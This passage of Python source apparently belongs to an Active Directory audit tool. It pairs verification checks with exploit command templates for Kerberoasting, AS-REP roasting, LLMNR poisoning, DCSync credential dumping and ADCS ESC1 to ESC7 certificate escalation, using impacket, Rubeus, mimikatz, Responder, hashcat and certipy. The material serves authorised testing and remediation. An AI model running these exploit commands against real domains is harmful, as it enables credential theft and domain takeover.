    # a transient service interference. Forcing is off for Production-sensitive.
    # (Kept on the GPOImmediateTask relation on purpose: dev-gpo-policy-rule is adding a
    # ``grouppolicyabuse`` technique for reversibility metadata; this interference
    # declaration must carry over to it at merge.)
    "gpoimmediatetask": "transient",
    **{
        _rel: "none"
        for _rel in (
            "addkeycredentiallink", "addmember", "addself", "adminto",
            "allextendedrights", "allowedtoact", "allowedtodelegate",
            "asreproasting", "backupoperatorescalation", "blankpassword",
            "canpsremote", "canrdp", "computerpre2k", "crossorgtgtdelegation",
            "dcsync", "dnsadminabuse", "dumpdpapi", "dumplsa", "dumplsass",
            "dumpsam", "extractrodckrbtgtsecret", "forcechangepassword",
            "forgerodcgoldenticket", "fullcontrolshare", "genericall",
            "genericwrite", "gpppassword", "guestsession",
            "passwordinfile", "passwordinshare",
            "hassession",
            "hasshadowcredentials", "kerberoasting", "kerberoskeylist",
            "mssql_impersonate_login", "mssql_openrowset_bulk_read",
            "mssql_seimpersonate_escalation", "mssql_token_theft_escalation",
            "mssql_trustworthy_db_escalation", "nopac", "owns", "passwordspray",
            "preparerodccredentialcaching", "printnightmare", "raisechild",
            "readgmsapassword", "readlapspassword", "readshare", "scheduledtask",
            "spnjack", "sqlaccess", "sqladmin", "timeroasting", "useraspass",
            "userdescription", "writeaccountrestrictions", "writedacl",
            "writelogonscript", "writeowner", "writeshare", "writespn",
            "xp_cmdshell", "zerologon",
        )
    },
}

# A relation ADscan never executes sends nothing, so its lockout and interference
# axes are settled by ``support_kind`` (the same rule as the environment axis
# above). A NEW executable relation is NOT covered here and stays undeclared.
for _rel, _entry_obj in ATTACK_STEP_CATALOG.items():
    if _entry_obj.support_kind in {"unsupported", "context"}:
        _LOCKOUT_DECLARATIONS.setdefault(_rel, ("not_applicable", ""))
        _SERVICE_INTERFERENCE_DECLARATIONS.setdefault(_rel, "none")

ATTACK_STEP_CATALOG = {  # type: ignore[assignment]
    _rel: replace(
        _entry_obj,
        family=_FAMILY_DECLARATIONS.get(_rel),
        lockout_risk=_LOCKOUT_DECLARATIONS.get(_rel, ("undeclared", ""))[0],
        lockout_guard=_LOCKOUT_DECLARATIONS.get(_rel, ("undeclared", ""))[1],
        service_interference=_SERVICE_INTERFERENCE_DECLARATIONS.get(_rel, "undeclared"),
    )
    for _rel, _entry_obj in ATTACK_STEP_CATALOG.items()
}


# ── Structured independent-verification blocks (verify / exploit / references) ─
#
# The ONE source for what a client runs to confirm a step by hand (``verify``)
# and, where the step is exploitable, its by-hand equivalent (``exploit``). Both
# the report and the didactic card read it; the legacy ``verify_windows`` /
# ``verify_linux`` / ``manual_command`` strings are DERIVED from it (see
# ``_derive_legacy_fields_from_verification``), so an entry listed here carries
# no legacy verify/manual overlay of its own. Shape and rules:
# ``adscan_core.reporting.verification_model``.
#
# Authoring rules (locked by tests/unit/services/test_verification_contract.py):
#   * ``command`` is a pure command: no ``#`` line, no trailing comment, no
#     ``Reference:``. Explanation goes in ``intro``, URLs in ``references``.
#   * ``{placeholder}`` tokens are filled from the scan (``{dc_ip}``,
#     ``{dc_fqdn}``, ``{domain}``, ``{auth_user}`` for a read-only query,
#     ``{executing_principal}`` for the principal that holds the right,
#     ``{target_identity}`` / ``{target_dn}`` / ``{template_name}`` /
#     ``{ca_name}`` ...). A secret is always a ``<password>``-style token and is
#     never filled. ``intro`` uses the readable ``{source}`` / ``{target}``.
#   * Windows verify is native Microsoft (RSAT ActiveDirectory, certutil,
#     dsacls, klist). Linux verify and exploit use the standard tool for the
#     technique as The Hacker Recipes documents it, Kerberos first where the
#     tool supports a password with ``-k``. A Windows exploit appears only where
#     a standard Windows method exists.
#   * ``intro`` is client-facing prose (the adscan-writing rules apply: no
#     em-dash, no colon used as a hinge) and names no competitor product.


def _vw(intro: str, command: str) -> dict[str, str]:
    """A Windows verify command for the client's sysadmin (native tooling)."""
    return {"platform": "windows", "audience": "sysadmin", "intro": intro, "command": command}


def _vl(intro: str, command: str) -> dict[str, str]:
    """A Linux verify command (the standard tool for the technique)."""
    return {"platform": "linux", "audience": "pentester", "intro": intro, "command": command}


def _xw(intro: str, command: str) -> dict[str, str]:
    """A Windows exploit command (a standard Windows method for the technique)."""
    return {"platform": "windows", "audience": "pentester", "intro": intro, "command": command}


def _xl(intro: str, command: str) -> dict[str, str]:
    """A Linux exploit command (the standard tool for the technique)."""
    return {"platform": "linux", "audience": "pentester", "intro": intro, "command": command}


def _for_methods(item: dict[str, str], *methods: str, fixed_when: str = "") -> dict[str, Any]:
    """``item`` declared as the check of the finding's remediation ``methods``.

    ``methods`` are the option keys of the step's finding (``step_finding_key``)
    the command checks, or :data:`METHOD_ANY`. ``fixed_when`` is what its output
    shows once fixed (a writer-pending marker until the writer delivers it; never
    rendered while pending). Per-method verification, spec
    ``docs/superpowers/specs/2026-12-12-per-method-verification-design.md``.
    """
    tagged: dict[str, Any] = {**item, "methods": list(methods)}
    if fixed_when:
        tagged["fixed_when"] = fixed_when
    return tagged


def _recipe(title: str, path: str) -> dict[str, str]:
    """A The Hacker Recipes reference (the source for identification and exploitation)."""
    return {"title": f"The Hacker Recipes: {title}", "url": f"https://www.thehacker.recipes/{path}"}


#: The impacket Kerberos switches shared by every impacket command below: ``-k``
#: mints the TGT from the supplied password (so an NTLM-disabled domain still
#: works), ``-dc-host`` is the KDC/LDAP SPN host, ``-dc-ip`` the address.
_IMPACKET_K = "-k -dc-ip {dc_ip} -dc-host {dc_fqdn}"

#: Read-only certipy enumeration as the scan account.
_CERTIPY_FIND = (
    "certipy find -k -dc-host {dc_fqdn} -dc-ip {dc_ip} "
    "-u {auth_user}@{domain} -p '<password>' -vulnerable -stdout"
)

#: The certipy credential prefix as the principal holding the right.
_CERTIPY_AS_EXECUTOR = "-u {executing_principal}@{domain} -p '<password>' -dc-ip {dc_ip}"

#: A Windows read of an object's ACL through the AD: drive, kept to the entries
#: held by the step's source principal.
_ACL_OF_TARGET = "(Get-Acl \"{target_ad_path}\").Access"

#: The Linux read of an object's ACL, kept to the source principal (read-only).
_DACLREAD = (
    "nxc ldap {dc_ip} -u {auth_user} -p '<password>' -M daclread "
    "-o TARGET_DN='{target_dn}' PRINCIPAL='{source_identity}' ACTION=read"
)

#: The authenticated bloodyAD prefix every ACL abuse command shares: Kerberos
#: first (``-k`` with the password mints the TGT, so an NTLM-disabled domain
#: still works), the DC by FQDN for the SPN and by IP for the connection. ``-k``
#: sits FIRST because it takes optional keywords and would otherwise swallow the
#: subcommand. The password is a secret token and is never filled.
_BLOODYAD_AS_EXECUTOR = (
    "bloodyAD -k --host {dc_fqdn} --dc-ip {dc_ip} -d {domain} "
    "-u {executing_principal} -p '<password>'"
)


_ADCS_CONFIG_PATH = "CN=Certificate Templates,CN=Public Key Services,CN=Services"

_ESC_AUTH = _xl(
    "Authenticate with the issued certificate. The domain controller returns a "
    "ticket for {impersonated_user} and the tool recovers its NT hash.",
    "certipy auth -pfx escalation.pfx -dc-ip {dc_ip}",
)

_ESC_REQUEST_AS_PRIVILEGED = _xl(
    "Request a certificate from {template} that names {impersonated_user} as its "
    "subject. The SID is embedded so a domain controller enforcing strong "
    "certificate mapping accepts it.",
    "certipy req " + _CERTIPY_AS_EXECUTOR + " -ca {ca_name} -template {template_name} "
    "-upn {impersonated_user}@{domain} -sid <privileged_user_sid> -out escalation",
)

_ESC_TEMPLATE_ATTRIBUTES = (
    "certutil -v -dstemplate {template_name} | Select-String -Pattern "
    "'msPKI-Certificate-Name-Flag','pKIExtendedKeyUsage','msPKI-Enrollment-Flag',"
    "'msPKI-RA-Signature'"
)

_ESC_TEMPLATE_ENROLLERS = _vw(
    "List who may enroll in {template}. The GUID is the Certificate-Enrollment "
    "extended right, so every Allow entry is a principal that can request this "
    "certificate.",
    "$cfg = (Get-ADRootDSE).configurationNamingContext\n"
    "(Get-Acl \"AD:CN={template_name}," + _ADCS_CONFIG_PATH + ",$cfg\").Access | "
    "Where-Object { $_.ObjectType -eq '0e10c968-78fb-11d2-90d4-00c04f79dc55' } | "
    "Select-Object IdentityReference,AccessControlType",
)

_ESC_FIND = _vl(
    "List the vulnerable templates and authorities with the scan account. This "
    "is read-only and requests no certificate.",
    _CERTIPY_FIND,
)


_VERIFICATION_OVERLAYS: dict[str, dict[str, Any]] = {
    "kerberoasting": {
        "verify": (
            _for_methods(
                _vw(
                    "List the service principal names registered on {target} and the "
                    "encryption types it accepts. Any value in servicePrincipalName "
                    "means every domain user can request a ticket encrypted with this "
                    "account's key.",
                    "Get-ADUser -Identity {target_identity} -Properties "
                    "servicePrincipalName,msDS-SupportedEncryptionTypes | Select-Object "
                    "SamAccountName,servicePrincipalName,msDS-SupportedEncryptionTypes",
                ),
                METHOD_ANY,
                fixed_when="The account exposes no roastable service ticket because it has no service principal name or accepts only AES with a strong key.",
            ),
            _for_methods(
                _vw(
                    "From any domain-joined machine, request a ticket for that service and "
                    "read the encryption type the domain controller chose. RC4-HMAC is the "
                    "weakest and the fastest to attack offline.",
                    "klist get {target_spn}",
                ),
                METHOD_ANY,
                fixed_when="The domain controller issues an AES ticket for the service instead of RC4.",
            ),
            _for_methods(
                _vl(
                    "Request the service ticket for {target} with the scan account. The "
                    "output is the hash an attacker would take offline, and requesting it "
                    "changes nothing in the directory.",
                    "impacket-GetUserSPNs " + _IMPACKET_K + " -request-user {target_identity} "
                    "'{domain}/{auth_user}:<password>'",
                ),
                METHOD_ANY,
                fixed_when="Requesting the service ticket yields no crackable RC4 hash.",
            ),
        ),
        "exploit": (
            _for_methods(
                _xl(
                    "Save the service ticket for {target} to a file.",
                    "impacket-GetUserSPNs " + _IMPACKET_K + " -request-user {target_identity} "
                    "-outputfile kerberoast.hashes '{domain}/{executing_principal}:<password>'",
                ),
                METHOD_ANY,
                fixed_when="There is no roastable service ticket to save.",
            ),
            _for_methods(
                _xl(
                    "Crack it offline. Mode 13100 is an RC4 ticket ($krb5tgs$23$), 19600 "
                    "an AES128 ticket ($krb5tgs$17$) and 19700 an AES256 ticket "
                    "($krb5tgs$18$).",
                    "hashcat -m 13100 kerberoast.hashes <wordlist>",
                ),
                METHOD_ANY,
                fixed_when="The recovered ticket no longer cracks because the account uses a strong or AES-only key.",
            ),
            _for_methods(
                _xw(
                    "From a domain-joined Windows host, request the service ticket for "
                    "{target} and print it as a crackable hash.",
                    "Rubeus.exe kerberoast /user:{target_identity} /nowrap",
                ),
                METHOD_ANY,
                fixed_when="Requesting the service ticket yields no crackable hash.",
            ),
        ),
        "references": (_recipe("Kerberoast", "ad/movement/kerberos/kerberoast"),),
    },
    "poisoncapturentlmv2crack": {
        "verify": (
            _vw(
                "Read whether LLMNR is turned off on the computer {target} signs in from. "
                "No value, or 1, means the computer still asks the local network for names "
                "DNS cannot resolve.",
                "Get-ItemProperty -Path "
                "'HKLM:\\SOFTWARE\\Policies\\Microsoft\\Windows NT\\DNSClient' "
                "-Name EnableMulticast -ErrorAction SilentlyContinue",
            ),
            _vw(
                "Read the NetBIOS over TCP/IP setting of each adapter. 0 or 1 means NetBIOS "
                "name queries are still broadcast; 2 means they are off.",
                "Get-CimInstance -ClassName Win32_NetworkAdapterConfiguration -Filter "
                "'IPEnabled=True' | Select-Object Description, TcpipNetbiosOptions",
            ),
            _vl(
                "From a machine on the same segment, listen without answering. Every LLMNR "
                "or NBT-NS request it reports is one a poisoner could answer.",
                "responder -I <interface> -A",
            ),
        ),
        "exploit": (
            _xl(
                "Answer the name-resolution requests on the segment and capture the "
                "NetNTLMv2 responses of the hosts that authenticate.",
                "responder -I <interface>",
            ),
            _xl(
                "Crack the captured NetNTLMv2 responses offline with hashcat mode 5600.",
                "hashcat -m 5600 netntlmv2.hashes <wordlist>",
            ),
        ),
        "references": (
            _recipe(
                "LLMNR, NBT-NS and mDNS spoofing",
                "ad/movement/mitm-and-coerced-authentications/llmnr-nbtns-mdns-spoofing",
            ),
        ),
    },
    "asreproasting": {
        "verify": (
            _vw(
                "Check whether {target} has Kerberos pre-authentication disabled. True "
                "means the domain controller hands data encrypted with the account's "
                "key to anyone who asks for it.",
                "Get-ADUser -Identity {target_identity} -Properties DoesNotRequirePreAuth | "
                "Select-Object SamAccountName,DoesNotRequirePreAuth",
            ),
            _vw(
                "List every account in the domain with pre-authentication disabled.",
                "Get-ADUser -LDAPFilter "
                "'(userAccountControl:1.2.840.113556.1.4.803:=4194304)' | "
                "Select-Object SamAccountName",
            ),
            _vl(
                "Ask the domain controller for {target}'s authentication response "
                "without any credential. A returned hash proves pre-authentication is "
                "off, and nothing is changed.",
                "impacket-GetNPUsers -no-pass -dc-ip {dc_ip} -format hashcat "
                "'{domain}/{target_identity}'",
            ),
        ),
        "exploit": (
            _xl(
                "Collect the response for every account with pre-authentication "
                "disabled into a file.",
                "impacket-GetNPUsers " + _IMPACKET_K + " -request -format hashcat "
                "-outputfile asrep.hashes '{domain}/{executing_principal}:<password>'",
            ),
            _xl(
                "Crack the responses offline with hashcat mode 18200.",
                "hashcat -m 18200 asrep.hashes <wordlist>",
            ),
            _xw(
                "From a domain-joined Windows host, collect the authentication "
                "response for {target} as a crackable hash.",
                "Rubeus.exe asreproast /user:{target_identity} /format:hashcat /nowrap",
            ),
        ),
        "references": (_recipe("AS-REP roasting", "ad/movement/kerberos/asreproast"),),
    },
    "dcsync": {
        "verify": (
            _for_methods(
                _vw(
                    "List every principal holding the two replication rights on the domain "
                    "object (Get-Changes and Get-Changes-All). Anything other than the "
                    "domain controllers, Domain Admins, Enterprise Admins and "
                    "Administrators can copy every password hash in the domain.",
                    "(Get-Acl \"AD:{domain_dn}\").Access | Where-Object { $_.ObjectType -in "
                    "'1131f6aa-9c07-11d1-f79f-00c04fc2dcd2','1131f6ad-9c07-11d1-f79f-00c04fc2dcd2' "
                    "} | Select-Object IdentityReference,ObjectType,AccessControlType",
                ),
                "revoke_replication_right",
                fixed_when="Only domain controllers and approved replication accounts hold the Get-Changes and Get-Changes-All extended rights on the domain head.",
            ),
            _for_methods(
                _vl(
                    "Read the replication rights on the domain object with the scan "
                    "account. This is read-only.",
                    "nxc ldap {dc_ip} -u {auth_user} -p '<password>' -M daclread "
                    "-o TARGET_DN='{domain_dn}' ACTION=read RIGHTS=DCSync",
                ),
                "revoke_replication_right",
                fixed_when="Reading the domain DACL no longer shows DCSync rights for this principal.",
            ),
        ),
        "gaps": (
        ),
        "exploit": (
            _for_methods(
                _xl(
                    "Replicate the krbtgt secret as {source} through the directory "
                    "replication service. The same request returns any account's hash.",
                    "impacket-secretsdump " + "-k -dc-ip {dc_ip} -just-dc-user krbtgt "
                    "'{domain}/{executing_principal}:<password>@{dc_fqdn}'",
                ),
                "revoke_replication_right",
            ),
            _for_methods(
                _xw(
                    "The same replication from a Windows host running as {source}.",
                    'mimikatz.exe "lsadump::dcsync /domain:{domain} /user:krbtgt" exit',
                ),
                "revoke_replication_right",
                fixed_when="A directory replication request from this principal is refused, so no account hashes can be dumped.",
            ),
            _for_methods(
                _xl(
                    "Rotating krbtgt twice and monitoring leaves the replication right intact, so this principal can still dump every password hash. Confirm whether a replication request still succeeds.",
                    "impacket-secretsdump -k -dc-ip {dc_ip} -just-dc-user krbtgt '{domain}/{executing_principal}:<password>@{dc_fqdn}'",
                ),
                "rotate_krbtgt_twice_monitor_sync",
            ),
        ),
        "references": (_recipe("DCSync", "ad/movement/credentials/dumping/dcsync"),),
    },
    "adcsesc1": {
        "verify": (
            _for_methods(
                _vw(
                    "Read {template}'s name flag and key usages. "
                    "CT_FLAG_ENROLLEE_SUPPLIES_SUBJECT together with Client Authentication "
                    "means the requester chooses whose identity the certificate carries.",
                    _ESC_TEMPLATE_ATTRIBUTES,
                ),
                "disable_enrollee_supplied_subject",
                "restrict_enrolment_strip_authentication_ekus",
                fixed_when="The template no longer allows both requester-supplied subjects and client authentication.",
            ),
            _for_methods(
                _ESC_TEMPLATE_ENROLLERS,
                "restrict_template_enrollment",
                "restrict_enrolment_strip_authentication_ekus",
                fixed_when="Only authorised principals hold the enrollment right on the template.",
            ),
            # certipy reports ESC1 only for a published template the querying
            # account can enroll in, without manager approval, with an
            # enrollee-supplied subject and client authentication
            # (Certipy commands/find.py, get_template_vulnerabilities), so the
            # template leaves the list whichever method closed it.
            _for_methods(
                _ESC_FIND,
                METHOD_ANY,
                fixed_when="The template is no longer listed as vulnerable.",
            ),
        ),
        "exploit": (
            _for_methods(
                _ESC_REQUEST_AS_PRIVILEGED,
                METHOD_ANY,
                fixed_when="Certificate requests that name another principal as the subject are refused.",
            ),
            _for_methods(_ESC_AUTH, METHOD_ANY),
        ),
        "references": (
            _recipe("Certificate templates", "ad/movement/adcs/certificate-templates"),
        ),
    },
    "adcsesc2": {
        "verify": (
            _for_methods(
                _vw(
                    "Read {template}'s key usages. The Any Purpose usage (2.5.29.37.0), or "
                    "no usage at all, makes the certificate valid for client "
                    "authentication and for requesting certificates on behalf of others.",
                    _ESC_TEMPLATE_ATTRIBUTES,
                ),
                "replace_purpose_no_eku_configuration",
                "lock_down_enrollment_require_manager",
                "require_manager_approval",
                fixed_when="The template no longer allows Any Purpose or empty usage, so it cannot authenticate or request on behalf of others.",
            ),
            _for_methods(
                _ESC_TEMPLATE_ENROLLERS,
                "restrict_template_enrollment",
                fixed_when="Only authorised principals hold the enrollment right on the template.",
            ),
            _for_methods(
                _ESC_FIND,
                METHOD_ANY,
                fixed_when="The template is no longer listed as vulnerable.",
            ),
        ),
        "exploit": (
            _for_methods(
                _xl(
                    "Request a certificate from {template}.",
                    "certipy req " + _CERTIPY_AS_EXECUTOR + " -ca {ca_name} "
                    "-template {template_name} -out agent",
                ),
                METHOD_ANY,
            ),
            _for_methods(
                _xl(
                    "Use it as an enrollment agent to request a User certificate on behalf "
                    "of {impersonated_user}.",
                    "certipy req " + _CERTIPY_AS_EXECUTOR + " -ca {ca_name} -template User "
                    "-pfx agent.pfx -on-behalf-of '{netbios_domain}\\{impersonated_user}' "
                    "-out escalation",
                ),
                METHOD_ANY,
            ),
            _for_methods(
                _ESC_AUTH,
                METHOD_ANY,
                fixed_when="Authenticating with a certificate from this template no longer returns a ticket for another principal.",
            ),
        ),
        "references": (
            _recipe("Certificate templates", "ad/movement/adcs/certificate-templates"),
        ),
    },
    "adcsesc3": {
        "verify": (
            _for_methods(
                _vw(
                    "Read {template}'s key usages. The Certificate Request Agent usage "
                    "(1.3.6.1.4.1.311.20.2.1) with no manager approval lets any enrollee "
                    "request certificates on behalf of other users.",
                    _ESC_TEMPLATE_ATTRIBUTES,
                ),
                "require_manager_approval",
                fixed_when="The template no longer includes the Certificate Request Agent usage without manager approval.",
            ),
            _for_methods(
                _ESC_TEMPLATE_ENROLLERS,
                "restrict_template_enrollment",
                fixed_when="Only authorised principals hold the enrollment right on the template.",
            ),
            _for_methods(
                _ESC_FIND,
                METHOD_ANY,
                fixed_when="The template is no longer listed as vulnerable.",
            ),
        ),
        "exploit": (
            _for_methods(
                _xl(
                    "Request an enrollment agent certificate from {template}.",
                    "certipy req " + _CERTIPY_AS_EXECUTOR + " -ca {ca_name} "
                    "-template {template_name} -out agent",
                ),
                METHOD_ANY,
            ),
            _for_methods(
                _xl(
                    "Use it to request a User certificate on behalf of {impersonated_user}.",
                    "certipy req " + _CERTIPY_AS_EXECUTOR + " -ca {ca_name} -template User "
                    "-pfx agent.pfx -on-behalf-of '{netbios_domain}\\{impersonated_user}' "
                    "-out escalation",
                ),
                METHOD_ANY,
            ),
            _for_methods(
                _ESC_AUTH,
                METHOD_ANY,
                fixed_when="Authenticating with a certificate from this template no longer returns a ticket for another principal.",
            ),
        ),
        "references": (
            _recipe("Certificate templates", "ad/movement/adcs/certificate-templates"),
        ),
    },
    "adcsesc4": {
        "verify": (
            _for_methods(
                _vw(
                    "List the write rights on {template}. A full-control, write, "
                    "WriteDacl or WriteOwner entry for a non-administrative principal lets "
                    "it reconfigure the template into an exploitable one.",
                    "$cfg = (Get-ADRootDSE).configurationNamingContext\n"
                    "(Get-Acl \"AD:CN={template_name}," + _ADCS_CONFIG_PATH + ",$cfg\").Access | "
                    "Where-Object { $_.ActiveDirectoryRights -match "
                    "'GenericAll|GenericWrite|WriteProperty|WriteDacl|WriteOwner' } | "
                    "Select-Object IdentityReference,ActiveDirectoryRights,AccessControlType",
                ),
                "revoke_template_write",
                "reset_template_acl_default_pki",
                fixed_when="No non-administrative principal holds write, WriteDacl, or WriteOwner rights on the template.",
            ),
            _for_methods(
                _ESC_FIND,
                "revoke_template_write",
                "reset_template_acl_default_pki",
                fixed_when="The template is no longer listed as vulnerable.",
            ),
        ),
        "exploit": (
            _for_methods(
                _xl(
                    "Rewrite {template} into a vulnerable configuration, saving the "
                    "original to a file first.",
                    "certipy template -k -dc-host {dc_fqdn} " + _CERTIPY_AS_EXECUTOR + " "
                    "-template {template_name} -save-configuration {template_name}.json "
                    "-write-default-configuration",
                ),
                METHOD_ANY,
            ),
            _for_methods(_ESC_REQUEST_AS_PRIVILEGED, METHOD_ANY),
            _for_methods(
                _ESC_AUTH,
                METHOD_ANY,
                fixed_when="Authenticating with a certificate from this template no longer returns a ticket for another principal.",
            ),
            _for_methods(
                _xl(
                    "Restore the template's original configuration.",
                    "certipy template -k -dc-host {dc_fqdn} " + _CERTIPY_AS_EXECUTOR + " "
                    "-template {template_name} -write-configuration {template_name}.json",
                ),
                METHOD_ANY,
            ),
        ),
        "references": (_recipe("Access controls", "ad/movement/adcs/access-controls"),),
    },
    "adcsesc5": {
        "verify": [
            {
                "platform": "windows",
                "audience": "sysadmin",
                "intro": (
                    "List the write rights on the NTAuthCertificates object. Write access for a "
                    "non-administrative principal lets it make the domain trust a certificate "
                    "authority it controls."
                ),
                "command": "$cfg = (Get-ADRootDSE).configurationNamingContext\n(Get-Acl \"AD:CN=NTAuthCertificates,CN=Public Key Services,CN=Services,$cfg\").Access | Where-Object { $_.ActiveDirectoryRights -match 'GenericAll|GenericWrite|WriteProperty|WriteDacl|WriteOwner' } | Select-Object IdentityReference,ActiveDirectoryRights,AccessControlType",
                "methods": ["remove_pki_object_write_access"],
                "fixed_when": "Non-administrative write access to the NTAuthCertificates object is removed.",
            },
            {
                "platform": "windows",
                "audience": "sysadmin",
                "intro": "List the certificate authorities the domain currently trusts for logon.",
                "command": "certutil -viewstore -enterprise NTAuth",
                "methods": ["remove_pki_object_write_access"],
                "fixed_when": (
                    "The NTAuth store contains only authorities the organisation deliberately "
                    "trusts."
                ),
            },
            {
                "platform": "linux",
                "audience": "pentester",
                "intro": (
                    "List the vulnerable templates and authorities with the scan account. This is "
                    "read-only and requests no certificate."
                ),
                "command": (
                    "certipy find -k -dc-host {dc_fqdn} -dc-ip {dc_ip} -u {auth_user}@{domain} -p "
                    "'<password>' -vulnerable -stdout"
                ),
                "methods": ["remove_pki_object_write_access"],
                "fixed_when": "ADCS enumeration no longer reports the ESC5 write exposure.",
            },
        ],
        "exploit": [
            {
                "platform": "windows",
                "audience": "pentester",
                "intro": (
                    "Publish a certificate authority you control into the NTAuth store, so "
                    "certificates it signs are accepted for domain logon. Remove it again "
                    "afterwards."
                ),
                "command": "certutil -dspublish -f <rogue_ca_certificate> NTAuthCA",
                "methods": ["remove_pki_object_write_access"],
            },
            {
                "platform": "linux",
                "audience": "pentester",
                "intro": "Forge a certificate for {impersonated_user} signed by that authority.",
                "command": (
                    "certipy forge -ca-pfx <rogue_ca_pfx> -upn {impersonated_user}@{domain} -sid "
                    "<privileged_user_sid> -out escalation"
                ),
                "methods": ["remove_pki_object_write_access"],
            },
            {
                "platform": "linux",
                "audience": "pentester",
                "intro": (
                    "Authenticate with the issued certificate. The domain controller returns a "
                    "ticket for {impersonated_user} and the tool recovers its NT hash."
                ),
                "command": "certipy auth -pfx escalation.pfx -dc-ip {dc_ip}",
                "methods": ["remove_pki_object_write_access"],
                "fixed_when": "Domain logon no longer accepts a certificate forged by a rogue authority.",
            },
            {
                "platform": "windows",
                "audience": "pentester",
                "intro": (
                    "Auditing only logs ACL changes, and tighter host controls leave the "
                    "rogue-authority write permission intact. The attack still works until that "
                    "write access is removed."
                ),
                "command": "certutil -dspublish -f <rogue_ca_certificate> NTAuthCA",
                "methods": ["tighten_control_ca_host_audit"],
            },
            {
                "platform": "linux",
                "audience": "pentester",
                "intro": (
                    "Forge a privileged user certificate signed by the rogue CA published in "
                    "NTAuth and authenticate. Tighter host control and auditing alone leave the "
                    "compromise standing."
                ),
                "command": (
                    "certipy forge -ca-pfx <rogue_ca_pfx> -upn {impersonated_user}@{domain} -sid "
                    "<privileged_user_sid> -out escalation"
                ),
                "methods": ["tighten_control_ca_host_audit"],
            },
        ],
        "gaps": [
            {
                "method": "tighten_control_ca_host_audit",
                "kind": "verify",
                "reason": (
                    "No directory read confirms tighter CA host controls or active auditing, so "
                    "verify both directly on the CA host and in the audit policy."
                ),
            },
        ],
        "references": [
            {
                "title": "The Hacker Recipes: Access controls",
                "url": "https://www.thehacker.recipes/ad/movement/adcs/access-controls",
            },
        ],
    },
    "adcsesc6": {
        "verify": (
            _for_methods(
                _vw(
                    "Read the policy flags of {ca_name} on the authority's server. "
                    "EDITF_ATTRIBUTESUBJECTALTNAME2 lets any enrollee add an arbitrary "
                    "identity to any certificate it requests.",
                    "certutil -config '<ca_host>\\{ca_name}' -getreg policy\\EditFlags",
                ),
                "disable_request_supplied_san_on_ca",
                fixed_when="The CA policy flags no longer include EDITF_ATTRIBUTESUBJECTALTNAME2, so requesters cannot supply an arbitrary subject alternative name.",
            ),
            _for_methods(
                _ESC_FIND,
                "disable_request_supplied_san_on_ca",
                fixed_when="ADCS enumeration no longer reports the ESC6 flag on the authority.",
            ),
            _for_methods(
                _xw(
                    "Verify that every domain controller enforces strong certificate binding in Full mode so certificates with a mismatched SAN are rejected.",
                    "Get-ItemProperty -Path 'HKLM:\\SYSTEM\\CurrentControlSet\\Services\\Kdc' -Name StrongCertificateBindingEnforcement",
                ),
                "lock_down_enrollment_enforce_strong",
            ),
        ),
        "gaps": (
        ),
        "exploit": (
            _for_methods(
                _xl(
                    "Request a certificate from any client-authentication template, "
                    "adding {impersonated_user} as the subject alternative name.",
                    "certipy req " + _CERTIPY_AS_EXECUTOR + " -ca {ca_name} -template User "
                    "-upn {impersonated_user}@{domain} -sid <privileged_user_sid> -out escalation",
                ),
                "disable_request_supplied_san_on_ca",
            ),
            _for_methods(
                _ESC_AUTH,
                "disable_request_supplied_san_on_ca",
                fixed_when="Requests with an arbitrary subject alternative name no longer produce a certificate that authenticates as another identity.",
            ),
            _for_methods(
                _xl(
                    "The authority still honours supplied SAN values and issues certificates whose embedded SID can satisfy strong binding. Test whether domain logon still accepts the impersonated identity.",
                    "certipy req {executing_principal} -ca {ca_name} -template User -upn {impersonated_user}@{domain} -sid <privileged_user_sid> -out escalation",
                ),
                "lock_down_enrollment_enforce_strong",
            ),
        ),
        "references": (
            _recipe("Certificate authority", "ad/movement/adcs/certificate-authority"),
        ),
    },
    "adcsesc7": {
        "verify": (
            _for_methods(
                _vw(
                    "Read the security settings of {ca_name} on the authority's server. "
                    "Manage CA or Manage Certificates held by a non-administrative "
                    "principal lets it approve its own requests.",
                    "certutil -config '<ca_host>\\{ca_name}' -getreg CA\\Security",
                ),
                "remove_ca_management_rights",
                fixed_when="CA security settings no longer grant Manage CA or Manage Certificates to the non-administrative principal.",
            ),
            _for_methods(
                _ESC_FIND,
                "remove_ca_management_rights",
                fixed_when="ADCS enumeration no longer reports the ESC7 management right.",
            ),
        ),
        "gaps": (
            {
                "method": "constrain_privilege_impact_pending_role",
                "kind": "verify",
                "reason": "Certificate Manager Restrictions cannot be read from outside the authority, so confirm them directly in the CA console.",
            },
        ),
        "exploit": (
            _for_methods(
                _xl(
                    "With Manage CA, make the principal you control a certificate officer.",
                    "certipy ca " + _CERTIPY_AS_EXECUTOR + " -ca {ca_name} "
                    "-add-officer {executing_principal}",
                ),
                "remove_ca_management_rights",
                "enforce_role_separation_ca",
            ),
            _for_methods(
                _xl(
                    "Enable the SubCA template on the authority.",
                    "certipy ca " + _CERTIPY_AS_EXECUTOR + " -ca {ca_name} -enable-template SubCA",
                ),
                "remove_ca_management_rights",
                "enforce_role_separation_ca",
            ),
            _for_methods(
                _xl(
                    "Request a SubCA certificate naming {impersonated_user}. The authority "
                    "denies it and prints a request ID, which the next command approves.",
                    "certipy req " + _CERTIPY_AS_EXECUTOR + " -ca {ca_name} -template SubCA "
                    "-upn {impersonated_user}@{domain} -sid <privileged_user_sid> -out escalation",
                ),
                "remove_ca_management_rights",
                "enforce_role_separation_ca",
            ),
            _for_methods(
                _xl(
                    "Approve the denied request as the officer, then retrieve the issued "
                    "certificate.",
                    "certipy ca " + _CERTIPY_AS_EXECUTOR + " -ca {ca_name} -issue-request <request_id>\n"
                    "certipy req " + _CERTIPY_AS_EXECUTOR + " -ca {ca_name} -retrieve <request_id> "
                    "-out escalation",
                ),
                "remove_ca_management_rights",
                "enforce_role_separation_ca",
            ),
            _for_methods(
                _ESC_AUTH,
                "remove_ca_management_rights",
                "enforce_role_separation_ca",
                fixed_when="The officer-and-SubCA self-approval chain no longer issues a usable certificate, including when role separation splits the two roles.",
            ),
            _for_methods(
                _xl(
                    "The principal still holds the management right and can approve requests inside the allowed restriction scope. The attack still works if a certificate is issued.",
                    "certipy ca -u {executing_principal}@{domain} -p '<password>' -dc-ip {dc_ip} -ca {ca_name} -enable-template SubCA\ncertipy req -u {executing_principal}@{domain} -p '<password>' -dc-ip {dc_ip} -ca {ca_name} -template SubCA -upn {impersonated_user}@{domain} -sid <privileged_user_sid> -out escalation",
                ),
                "constrain_privilege_impact_pending_role",
            ),
        ),
        "references": (
            _recipe("Certificate authority", "ad/movement/adcs/certificate-authority"),
        ),
    },
    "adcsesc8": {
        "verify": (
            _for_methods(
                _vw(
